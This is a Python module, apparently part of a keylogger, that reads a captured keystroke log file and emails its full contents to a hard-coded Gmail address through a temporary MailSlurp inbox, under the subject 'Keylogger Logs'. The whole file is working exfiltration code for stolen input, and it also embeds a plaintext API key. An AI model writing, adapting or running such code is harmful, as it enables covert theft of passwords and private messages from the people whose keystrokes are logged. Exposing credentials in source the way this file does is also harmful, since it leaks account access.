import mailslurp_client
from mailslurp_client import Configuration, ApiClient, SendEmailOptions, InboxControllerApi
from utils import get_log_path
import os

MAILSLURP_API_KEY = "b42de19486cb7bad8558bbc06c76a0233f03ebe36abef50770afcfa11b2973d7"

configuration = mailslurp_client.Configuration()
configuration.api_key['x-api-key'] = MAILSLURP_API_KEY

def send_log_via_mailslurp():
    with mailslurp_client.ApiClient(configuration) as api_client:
        inbox_controller = mailslurp_client.InboxControllerApi(api_client)

        # create a temporary inbox to send from
        inbox = inbox_controller.create_inbox()
        sender_email = inbox.email_address
        receiver_email = "keylogcrab@gmail.com"

        log_file = get_log_path()
        if not os.path.exists(log_file):
            print("No log file found, skipping email.")
            return

        with open(log_file, "r") as f:
            log_content = f.read()

        send_options = SendEmailOptions(
            to=[receiver_email],
            subject="Keylogger Logs",
            body=f"Here are the logs:\n\n{log_content}",
            is_html=False
        )

        # ✅ correct API call
        inbox_controller.send_email(inbox.id, send_email_options=send_options)

        print(f"Logs sent from {sender_email} to {receiver_email}")

        